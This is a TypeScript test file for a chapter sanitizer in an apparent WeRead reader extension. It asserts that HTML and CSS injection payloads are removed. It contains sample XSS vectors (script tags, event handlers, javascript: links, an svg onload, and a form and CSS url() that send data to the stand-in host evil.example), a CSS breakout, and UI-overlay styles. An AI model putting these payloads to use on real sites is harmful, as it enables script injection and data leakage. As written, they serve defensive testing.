import test from "node:test";
import assert from "node:assert/strict";
import {
  sanitizeChapterCss,
  sanitizeChapterHtml,
} from "../src/services/chapterSanitizer";

test("sanitizeChapterHtml decodes entity-encoded payloads and strips active content & third-party images", () => {
  const dirty = `
    <!-- <script>bad()</script> -->
    &lt;script&gt;alert(1)&lt;/script&gt;
    &lt;img src="https://evil.example/track.png" onerror="evil()" /&gt;
    <p class="para" onclick="steal()">第一段<a href="javascript:alert(1)">坏链接</a><a href="#note1">脚注</a></p>
    <script>window.acquireVsCodeApi().postMessage({command:"WEREAD_ADD_THOUGHT"})</script>
    <img src="https://cdn.weread.qq.com/pic.png" onerror="evil()" alt="插图" />
    <img src="https://tracker.thirdparty.example/pixel.gif" alt="追踪像素" />
    <img src="data:image/svg+xml;base64,PHN2Zz4=" />
    <iframe src="https://evil.example"></iframe>
    <svg onload="evil()"><script>1</script></svg>
    <form action="https://evil.example"><input name="x" /></form>
  `;

  const clean = sanitizeChapterHtml(dirty);
  assert.equal(/<script/i.test(clean), false);
  assert.equal(/<iframe/i.test(clean), false);
  assert.equal(/<svg/i.test(clean), false);
  assert.equal(/<form/i.test(clean), false);
  assert.equal(/on(?:click|error|load)\s*=/i.test(clean), false);
  assert.equal(/javascript:/i.test(clean), false);
  assert.equal(/data:image\/svg\+xml/i.test(clean), false);
  assert.equal(clean.includes("evil.example"), false);
  assert.equal(clean.includes("tracker.thirdparty.example"), false);
  assert.ok(clean.includes("第一段"));
  assert.ok(clean.includes('href="#note1"'));
  assert.ok(clean.includes('src="https://cdn.weread.qq.com/pic.png"'));
});

test("sanitizeChapterCss scopes rules to chapter content and blocks UI-hijacking properties", () => {
  const dirty = `
    /* trick */
    @import url("https://evil.example/a.css");
    body, .reader-header { position: fixed; z-index: 9999; pointer-events: none; color: #333; }
    p { line-height: 1.8; background: url("https://evil.example/leak?x=1"); width: expression(alert(1)); }
    </style><script>alert(1)</script><style>
  `;
  const clean = sanitizeChapterCss(dirty);
  assert.equal(/<\/style>/i.test(clean), false);
  assert.equal(/@import/i.test(clean), false);
  assert.equal(/expression\s*\(/i.test(clean), false);
  assert.equal(/evil\.example/i.test(clean), false);
  assert.equal(/position\s*:/i.test(clean), false);
  assert.equal(/z-index\s*:/i.test(clean), false);
  assert.equal(/pointer-events\s*:/i.test(clean), false);
  assert.ok(clean.includes(".weread-app .xhtml-content .reader-header"));
  assert.ok(clean.includes(".weread-app .xhtml-content p"));
  assert.ok(clean.includes("line-height: 1.8"));
});
